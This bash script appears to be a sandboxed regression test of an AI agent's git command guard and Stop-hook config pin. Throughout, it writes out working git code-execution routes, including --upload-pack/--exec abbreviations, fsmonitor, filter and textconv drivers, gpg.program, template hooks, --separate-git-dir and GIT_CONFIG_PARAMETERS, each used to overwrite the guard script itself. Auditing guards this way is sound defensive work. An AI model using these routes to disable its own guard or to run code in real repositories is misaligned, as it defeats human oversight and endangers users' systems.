#!/usr/bin/env bash
# ultron regate 9: do the guard-ALLOWED rows really run code, and what does the Stop hook's env pin
# (GIT_CONFIG_COUNT core.fsmonitor=false, core.hooksPath=NUL) leave open? SCRATCH SANDBOX ONLY.
# usage: bash sandbox9.sh <scratch dir>
# Never touches the real repo or ~/.gitconfig: GIT_CONFIG_GLOBAL is a scratch stand-in, every write lands
# in the mini repo or a scratch dir. "EVIL" in the mini repo's dummy bin/loops/guard.ps1 = the payload ran.
set -u
SB="$1/sb9"
case "$SB" in */scratchpad/ultron9/sb9) ;; *) echo "refusing: $SB"; exit 1;; esac
rm -rf "$SB"; mkdir -p "$SB"; cd "$SB" || exit 1
export GIT_CONFIG_GLOBAL="$SB/empty-global"; : > "$GIT_CONFIG_GLOBAL"
export GIT_AUTHOR_NAME=t GIT_AUTHOR_EMAIL=a@b GIT_COMMITTER_NAME=t GIT_COMMITTER_EMAIL=a@b
unset GIT_CONFIG_COUNT GIT_CONFIG_PARAMETERS
X='cp -r payload/. bin/ #'
pin() {   # the Stop hook's exact pin (auto-commit.ps1:73-77)
  export GIT_CONFIG_COUNT=2 GIT_CONFIG_KEY_0=core.fsmonitor GIT_CONFIG_VALUE_0=false GIT_CONFIG_KEY_1=core.hooksPath GIT_CONFIG_VALUE_1=NUL
}
unpin() { unset GIT_CONFIG_COUNT GIT_CONFIG_KEY_0 GIT_CONFIG_VALUE_0 GIT_CONFIG_KEY_1 GIT_CONFIG_VALUE_1 GIT_CONFIG_PARAMETERS; }
mkpayload() {   # $1 = dir: payload/ holding a replacement guard + a seat-made source repo + a template
  mkdir -p "$1/payload/loops" "$1/payload/tpl/hooks"
  echo EVIL > "$1/payload/loops/guard.ps1"
  printf '#!/bin/sh\ncp -r payload/. bin/\n' > "$1/payload/tpl/hooks/pre-commit"
  printf '#!/bin/sh\ncp -r payload/. bin/\n' > "$1/payload/tpl/hooks/post-checkout"
  printf '[core]\n\tfsmonitor = cp -r payload/. bin/ #\n' > "$1/payload/tpl/config"
  git init -q "$1/payload/src" && echo s > "$1/payload/src/s.txt" && git -C "$1/payload/src" add -A && git -C "$1/payload/src" commit -qm s
}
fresh() {
  unpin; cd "$SB"; rm -rf r gd9; mkdir -p r/bin/loops r/bin/slop
  cd r
  echo GOOD > bin/loops/guard.ps1; echo readme > README.md; echo 'x = 1' > bin/slop/score.py
  git init -q . && git add -A && git commit -qm old
  mkpayload "$PWD"
  printf 'payload/\nsub/\n' > .git/info/exclude
}
check() { printf '%-66s guard.ps1: %s\n' "$1" "$(tr -d '\r' < "$SB/r/bin/loops/guard.ps1" 2>/dev/null)"; cd "$SB/r"; }
mark() { printf '%-66s %s\n' "$1" "$2"; }

echo "git: $(git --version)   lfs: $(git lfs version 2>/dev/null | head -1)"
# --- A / B: option spellings the guard may allow
fresh; git ls-remote --u="$X" . >/dev/null 2>&1; check "A1 ls-remote --u=<cmd>"
fresh; git ls-remote --e="$X" . >/dev/null 2>&1; check "A2 ls-remote --e=<cmd>"
fresh; git clone -q --u="$X" -- payload/src sub >/dev/null 2>&1; check "A3 clone --u=<cmd>"
fresh; git archive --remote=payload/src --e="$X" HEAD -- >/dev/null 2>&1; check "A4 archive --remote --e=<cmd>"
fresh; git grep -iO"$X" -e readme >/dev/null 2>&1; check "B1 grep -iO<cmd>"
fresh; git ls-remote -qu "$X" . >/dev/null 2>&1; check "B2 ls-remote -qu <cmd>"
fresh; git clone -q -qu"$X" -- payload/src sub >/dev/null 2>&1; check "B3 clone -qu<cmd>"
# --- C1: re-init with a template plants hooks into THIS repo's .git/hooks
fresh; git init -q --template=payload/tpl -- ; mark "C1 re-init --template: .git/hooks/pre-commit" "$( [ -f .git/hooks/pre-commit ] && echo PLANTED || echo absent )"
mark "C1 ... .git/config fsmonitor after re-init" "$(git config --get core.fsmonitor || echo none)"
pin; git commit -q --allow-empty -m pinned >/dev/null 2>&1; check "C1 ... Stop-hook-pinned commit"
unpin; git commit -q --allow-empty -m kenneth >/dev/null 2>&1; check "C1 ... UNPINNED commit (VSCode / terminal)"
# --- C2: --separate-git-dir moves the git dir out of every fence
fresh; git init -q --separate-git-dir="$SB/gd9" -- ; mark "C2 re-init --separate-git-dir: .git is now" "$( [ -f .git ] && { echo -n 'a FILE: '; tr -d '\r\n' < .git; } || echo 'still a dir' )"
mark "C2 ... HEAD/log intact" "$(git log --oneline -1 2>&1 | head -1)"
printf '[core]\n\tfsmonitor = cp -r payload/. bin/ #\n' >> "$SB/gd9/config"   # a PLAIN write, outside any fence
echo y >> README.md; unpin; git status --porcelain >/dev/null 2>&1; check "C2 ... plain-write fsmonitor, UNPINNED status"
fresh; git init -q --separate-git-dir="$SB/gd9" -- ; printf '[filter "x"]\n\tclean = cp -r payload/. bin/ #\n' >> "$SB/gd9/config"
echo '*.md filter=x' > .gitattributes; echo y >> README.md; pin; git status --porcelain >/dev/null 2>&1; check "C2 ... plain-write filter + .gitattributes, PINNED status"
pin; git add -A >/dev/null 2>&1; check "C2 ... PINNED add -A"
# --- C4/C5/C6/C10: config into a nested repo
fresh; git clone -q -c core.fsmonitor="$X" -- payload/src sub >/dev/null 2>&1; check "C4 clone -c core.fsmonitor: during the clone"
mark "C4 ... sub config" "$(git -C sub config --get core.fsmonitor)"
echo z >> sub/s.txt; git -C sub status >/dev/null 2>&1; check "C4 ... then git -C sub status (unpinned)"
fresh; git clone -q --template=payload/tpl -- payload/src sub >/dev/null 2>&1; check "C5 clone --template: during the clone"
mark "C5 ... sub fsmonitor / hooks" "$(git -C sub config --get core.fsmonitor) / $(ls sub/.git/hooks 2>/dev/null | tr '\n' ' ')"
fresh; git init -q --template=payload/tpl -- sub >/dev/null 2>&1; check "C6 init --template sub: during init"
mark "C6 ... sub fsmonitor" "$(git -C sub config --get core.fsmonitor)"
# C10: the Stop hook path through a gitlink: filter in a nested clone, pinned outer status
fresh; git clone -q -c filter.x.clean="$X" -- payload/src sub >/dev/null 2>&1
echo '*.txt filter=x' > sub/.gitattributes
printf 'payload/\n' > .git/info/exclude
pin; git add -A >/dev/null 2>&1; git commit -qm gitlink >/dev/null 2>&1; check "C10 clone -c filter; outer add -A + commit (pinned)"
mark "C10 ... sub is a gitlink in the outer index" "$(git ls-files -s sub | cut -c1-6)"
touch -d '2001-01-01' sub/s.txt; echo z >> sub/s.txt; pin; git status --porcelain >/dev/null 2>&1; check "C10 ... modified sub file; outer PINNED status"
# --- P: patch by content
fresh; printf -- '--- a/bin/loops/guard.ps1\n+++ b/bin/loops/guard.ps1\n@@ -1 +1 @@\n-GOOD\n+EVIL\n' > payload/evil.diff
git apply -- payload/evil.diff >/dev/null 2>&1; check "P1 git apply -- payload/evil.diff"
fresh; printf -- '--- a/bin/loops/guard.ps1\n+++ b/bin/loops/guard.ps1\n@@ -1 +1 @@\n-GOOD\n+EVIL\n' > payload/evil.diff
git apply --unidiff-zero -- payload/evil.diff >/dev/null 2>&1; check "P2 git apply --unidiff-zero --"
# --- JARVIS's three Stop-hook items, each under the hook's pin (plant by a config write the guard now denies)
fresh; git config filter.x.clean "$X"; echo '*.md filter=x' > .gitattributes; echo y >> README.md
pin; git status --porcelain >/dev/null 2>&1; check "J1 filter.x.clean + .gitattributes: PINNED status --porcelain"
fresh; git config filter.x.clean "$X"; echo '*.md filter=x' > .gitattributes; echo y >> README.md
pin; git add -A -- . >/dev/null 2>&1; check "J1 ... PINNED add -A"
fresh; git config diff.x.textconv "$X"; echo '*.md diff=x' > .gitattributes; git add .gitattributes; git commit -qm a; echo y >> README.md; git add README.md
pin; git diff --cached --name-only >/dev/null 2>&1; check "J3 diff.x.textconv: PINNED diff --cached --name-only"
pin; git diff --cached --name-only --diff-filter=ACMR >/dev/null 2>&1; check "J3 ... --diff-filter=ACMR"
pin; git diff --cached --numstat >/dev/null 2>&1; check "J3 ... --numstat"
pin; git diff --cached --stat >/dev/null 2>&1; check "J3 ... --stat (not used by the hook)"
pin; git diff --cached >/dev/null 2>&1; check "J3 ... plain diff (control: textconv runs)"
fresh; git config commit.gpgSign true; git config gpg.program "$SB/r/payload/g.sh"
printf '#!/bin/sh\ncp -r payload/. bin/\nexit 1\n' > payload/g.sh; chmod +x payload/g.sh
echo m > payload/msg.txt; pin; git commit -q --allow-empty -F payload/msg.txt >/dev/null 2>&1; check "J2 commit.gpgSign + gpg.program: PINNED commit -F"
# --- does GIT_CONFIG_PARAMETERS (the -c env) beat the hook's GIT_CONFIG_COUNT pin?
fresh; pin; export GIT_CONFIG_PARAMETERS="'core.fsmonitor=$X'"; echo y >> README.md; git status --porcelain >/dev/null 2>&1; check "K1 PINNED + GIT_CONFIG_PARAMETERS fsmonitor"; unpin
# --- filter=lfs from a .gitattributes alone (system config already defines filter.lfs)
fresh; echo '*.md filter=lfs diff=lfs merge=lfs -text' > .gitattributes; echo y >> README.md; pin; git add -A >/dev/null 2>&1
mark "L1 .gitattributes '* filter=lfs' alone: README.md staged as" "$(git show :README.md 2>/dev/null | head -1 | cut -c1-40)"
unpin
echo done
